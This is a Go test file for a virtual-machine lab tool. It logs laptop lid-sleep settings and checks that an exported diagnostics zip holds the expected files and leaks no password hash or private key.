func TestLidSetting(t *testing.T) {
	laptop := hasBattery()
	sleeps, err := lidSleepsOnAC()
	if err != nil {
		t.Fatal(err)
	}
	t.Logf("laptop %v, lid sleeps on AC %v", laptop, sleeps)
}

func TestLabDiagnostics(t *testing.T) {
	home := t.TempDir()
	t.Setenv("USERPROFILE", home)
	lab := newLab(t.TempDir())
	if err := lab.saveMachine(labVM{ID: "0123456789ab", Name: "web", PasswordHash: "$6$salt$secret-hash"}); err != nil {
		t.Fatal(err)
	}
	path, err := lab.exportDiagnostics()
	if err != nil {
		t.Fatal(err)
	}
	reader, err := zip.OpenReader(path)
	if err != nil {
		t.Fatal(err)
	}
	defer reader.Close()
	var names []string
	for _, file := range reader.File {
		names = append(names, file.Name)
		in, _ := file.Open()
		data, _ := io.ReadAll(in)
		in.Close()
		if strings.Contains(string(data), "secret-hash") || strings.Contains(string(data), "PRIVATE KEY") {
			t.Fatalf("%s holds a secret", file.Name)
		}
	}
	if got := strings.Join(names, ","); !strings.Contains(got, "lab.json") || !strings.Contains(got, "machines/web-0123456789ab/vm.json") {
		t.Fatalf("files: %s", got)
	}
}
